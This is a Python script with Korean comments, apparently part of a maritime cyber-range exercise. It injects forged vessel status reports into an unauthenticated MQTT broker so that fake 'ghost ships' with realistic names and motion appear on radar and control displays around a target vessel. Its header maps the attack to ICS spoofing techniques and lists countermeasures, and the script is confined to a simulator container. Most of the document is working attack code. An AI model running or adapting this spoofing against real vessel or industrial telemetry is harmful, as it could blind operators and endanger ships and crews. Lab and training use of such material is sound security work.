"""
유령선 — 가짜 선박 다수 주입 (유령선 공격) — PART B(통신 중계 계층) · 찬민
----------------------------------------------------------------------
MITRE ATT&CK for ICS : T0856 (Spoof Reporting Message)
STRIDE               : Spoofing

[취약 원리]
  브로커가 익명 접속을 허용(allow_anonymous true)하고, 선박 상태 보고
  ship/<id>/status 에 발신자 인증이 없다. 레이더(8081)와 관제(8080)는
  이 보고를 '그대로 믿고' 물표로 그린다. 따라서 존재하지 않는 배의 상태를
  꾸며서 발행하면, 화면에 유령선이 그대로 나타난다.

[피해]
  레이더(localhost:8081)에 가짜 선박이 5척 이상 동시에 나타나 자선 주위를
  둘러싼다 → 관제사가 진짜 배와 가짜 배를 구분하지 못하고, CPA/TCPA 경보가
  뒤섞여 상황 인지(SA)가 무너진다. ROC 지도(8080)에도 함께 접속한 것처럼 보인다.

[대책]
  상태 보고 서명/인증(정상 선박만 신뢰), 브로커 접근통제(ACL),
  선박 등록 목록(화이트리스트) 기반 물표 필터링.

※ 시뮬레이터(docker shipnet) 안에서만 동작. 브로커는 호스트로 노출돼 있지 않으므로
  반드시 attacker 컨테이너에서 실행한다.

  실행:
    docker compose run --rm attacker python attacker/b_ghost_ship.py
    docker compose run --rm attacker python attacker/b_ghost_ship.py --count 8 --seconds 120 --radius-nm 3
"""
import os
import json
import math
import time
import random
import argparse

import paho.mqtt.client as mqtt
import c_common as cc

NM_M = 1852.0
KN_MS = 0.514444

# 자선(레이더 중심)이 안 잡힐 때 쓸 기본 중심 = ship_a 정박지 부근
FALLBACK_CENTER = (
    float(os.environ.get("HOME_LAT", "37.3100")),
    float(os.environ.get("HOME_LON", "126.3000")),
)
# 유령선에 붙일 그럴듯한 이름들 (관제사가 진짜로 착각하도록)
GHOST_NAMES = ["어선-7", "어선-12", "예인선-3", "화물선-A", "급유선-2",
               "낚싯배-5", "바지선-9", "어선-21", "여객선-B", "경비정-4"]


def offset(lat, lon, brg_deg, dist_m):
    """중심(lat,lon)에서 방위 brg_deg(도)·거리 dist_m(m) 떨어진 좌표 (평면 근사)."""
    b = math.radians(brg_deg)
    dlat = dist_m * math.cos(b) / 111320.0
    dlon = dist_m * math.sin(b) / (111320.0 * math.cos(math.radians(lat)))
    return lat + dlat, lon + dlon


def spawn_ghosts(n, radius_nm, prefix):
    """자선 기준 상대 배치(방위·거리)와 침로·속력을 가진 유령선 n척을 만든다."""
    ghosts = []
    for i in range(n):
        ghosts.append({
            "id": f"{prefix}{i+1:02d}",
            "name": GHOST_NAMES[i % len(GHOST_NAMES)],
            "brg": random.uniform(0, 360),                 # 자선 기준 방위
            "dist": random.uniform(0.5, radius_nm) * NM_M, # 자선으로부터 거리(m)
            "hdg": random.uniform(0, 360),                 # 침로
            "speed": round(random.uniform(3, 11), 1),      # 속력(kn)
            "turn": random.uniform(-6, 6),                 # 초당 선회율(도) — 살아있는 것처럼
        })
    return ghosts


def ghost_report(g, center):
    """유령선 1척의 가짜 상태 보고(report)를 만든다. 정상 선박 보고와 같은 형식."""
    lat, lon = offset(center[0], center[1], g["brg"], g["dist"])
    return {
        "ship_id": g["id"],
        "lat": round(lat, 6),
        "lon": round(lon, 6),
        "heading": round(g["hdg"] % 360, 1),
        "speed": g["speed"],
        "rudder": 0,
        "rpm": 120,
        "mode": "auto",
        "cmd_source": "ghost",       # 정상 보고엔 없는 표식(시연 분석용)
        "name": g["name"],
        "ts": time.time(),
    }


def run(count, seconds, radius_nm, center_id, prefix, interval):
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="attacker-b-ghost")
    c.connect(cc.BROKER_HOST, cc.BROKER_PORT, 60)
    c.loop_start()

    ghosts = spawn_ghosts(count, radius_nm, prefix)
    print(f"[유령선] 가짜 선박 {count}척 생성 — ship/<id>/status 에 보고 주입 시작", flush=True)
    for g in ghosts:
        print(f"    + {g['id']} ({g['name']})  방위 {g['brg']:.0f}°  거리 {g['dist']/NM_M:.1f}NM  "
              f"침로 {g['hdg']:.0f}°  {g['speed']}kn", flush=True)

    end = time.time() + seconds
    ticks = 0
    try:
        while time.time() < end:
            # 자선(레이더 중심) 실시간 위치를 따라다녀 항상 화면 안에 머무르게 한다
            center = FALLBACK_CENTER
            try:
                st = cc.get_state().get(center_id)
                if st and st.get("lat") is not None:
                    center = (st["lat"], st["lon"])
            except Exception:
                pass  # ROC 조회 실패 시 기본 중심 사용

            for g in ghosts:
                # 유령선을 '살아있는 것처럼' 조금씩 움직인다
                g["hdg"] = (g["hdg"] + g["turn"] * interval) % 360
                g["brg"] = (g["brg"] + random.uniform(-1.5, 1.5)) % 360
                g["dist"] = min(max(g["dist"] + random.uniform(-40, 40), 300), radius_nm * NM_M)
                c.publish(f"ship/{g['id']}/status", json.dumps(ghost_report(g, center)))

            ticks += 1
            if ticks % 5 == 0:
                print(f"    … {int(end - time.time())}s 남음 · 유령선 {count}척 보고 중", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[유령선] 사용자 중단", flush=True)

    c.loop_stop()
    c.disconnect()
    print(f"[유령선] 종료 — {count}척 × {ticks}회 보고 주입.", flush=True)
    print("        (레이더는 보고가 끊긴 배를 약 5초 뒤 'LOST'로 표시한 뒤 사라집니다.)", flush=True)


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="유령선 공격(가짜 선박 다수 주입)")
    ap.add_argument("--count", type=int, default=6, help="유령선 척수 (기본 6, 최소 5 권장)")
    ap.add_argument("--seconds", type=int, default=120, help="공격 지속 시간(초)")
    ap.add_argument("--radius-nm", type=float, default=3.0, help="자선 기준 분포 반경(해리)")
    ap.add_argument("--center", default="ship_a", help="따라다닐 자선 id (레이더 중심)")
    ap.add_argument("--prefix", default="ghost", help="유령선 id 접두어")
    ap.add_argument("--interval", type=float, default=1.0, help="보고 주기(초)")
    a = ap.parse_args()
    if a.count < 5:
        print(f"[주의] 관제 혼란 시연에는 5척 이상을 권장합니다 (현재 {a.count}척).", flush=True)
    run(a.count, a.seconds, a.radius_nm, a.center, a.prefix, a.interval)
